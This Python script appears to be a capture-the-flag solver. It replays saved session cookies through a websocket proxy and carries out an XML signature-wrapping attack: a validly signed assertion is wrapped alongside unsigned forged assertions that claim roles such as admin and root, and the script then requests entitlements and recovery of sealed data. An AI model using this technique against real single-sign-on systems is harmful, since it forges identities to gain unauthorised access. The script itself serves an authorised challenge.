import asyncio, http.cookiejar, json, os, sys, websockets

PLATFORM = 'D:/buraq-ctf/_platform'
CJ_PATH = os.path.join(PLATFORM, 'cookies_m21.txt')
CF_PATH = os.path.join(PLATFORM, 'cf_cookies.json')

def get_cookies():
    cj = http.cookiejar.MozillaCookieJar(CJ_PATH)
    cj.load(ignore_discard=True, ignore_expires=True)
    if os.path.exists(CF_PATH):
        import requests as rq
        for c in json.load(open(CF_PATH)):
            cj.set_cookie(rq.cookies.create_cookie(c['name'], c['value'], domain=c['domain'], path=c['path'], secure=True))
    return '; '.join(f'{c.name}={c.value}' for c in cj)

ENTRY = sys.argv[1]

async def do_req(method, path, body=None):
    for attempt in range(3):
        try:
            url = f'wss://buraqctf.com/api/proxy/{ENTRY}'
            cookie = get_cookies()
            headers = {'Cookie': cookie, 'Origin': 'https://buraqctf.com', 'User-Agent': 'Mozilla/5.0'}
            async with websockets.connect(url, additional_headers=headers, max_size=None,
                                           ping_interval=None, close_timeout=5, open_timeout=15) as ws:
                if body is not None:
                    data = json.dumps(body)
                    r = (f'{method} {path} HTTP/1.1\r\nHost: localhost\r\n'
                         f'Content-Type: application/json\r\nContent-Length: {len(data.encode("utf-8"))}\r\n'
                         f'Connection: close\r\n\r\n{data}')
                else:
                    r = f'{method} {path} HTTP/1.1\r\nHost: localhost\r\nConnection: close\r\n\r\n'
                await ws.send(r.encode('utf-8'))
                resp = b''
                try:
                    async for msg in ws:
                        resp += msg if isinstance(msg, bytes) else msg.encode()
                except:
                    pass
                s = resp.decode('utf-8', errors='replace')
                if '\r\n\r\n' in s:
                    h, b = s.split('\r\n\r\n', 1)
                    return int(h.split(' ', 2)[1]), b
                return 0, s
        except Exception as e:
            if attempt < 2:
                await asyncio.sleep(2)
            else:
                return -1, str(e)

async def main():
    import xml.etree.ElementTree as ET
    
    # Get assertion
    s, b = await do_req('POST', '/assertion', {})
    xml = json.loads(b)['xml']
    root = ET.fromstring(xml)
    aid = root.find('Assertion').get('Id')
    sig = root.find('Signature').text
    
    # Try different roles and see what /entitle accepts
    roles = ['admin', 'archiver', 'owner', 'sealed-read', 'recovery', 'entitlement', 'signer', 'issuer', 'root']
    
    ns = 'urn:archive:entitlements'
    ent_xml = f'<Rights xmlns="{ns}"><Right>sealed-read</Right></Rights>'
    
    for role in roles:
        await asyncio.sleep(1)
        wrapped = (f'<Envelope><Assertion Id="{aid}"><Role>reader</Role></Assertion>'
                   f'<Signature Reference="#{aid}">{sig}</Signature>'
                   f'<Assertion><Role>{role}</Role></Assertion></Envelope>')
        s, b = await do_req('POST', '/verify', {'xml': wrapped})
        if s != 200:
            print(f'Role {role}: verify failed [{s}] {b}')
            continue
        identity = json.loads(b)['identity']
        
        await asyncio.sleep(0.5)
        s, b = await do_req('POST', '/entitle', {'identity': identity, 'xml': ent_xml})
        print(f'Role {role}: entitle [{s}] {b}')
        
        if s == 200:
            print(f'SUCCESS with role {role}!')
            # Try recover
            await asyncio.sleep(0.5)
            ent_data = json.loads(b)
            ent_token = ent_data.get('entitlement', ent_data.get('token', str(ent_data)))
            s, b = await do_req('POST', '/recover', {'entitlement': ent_token})
            print(f'Recover: [{s}] {b}')
            return

asyncio.run(main())
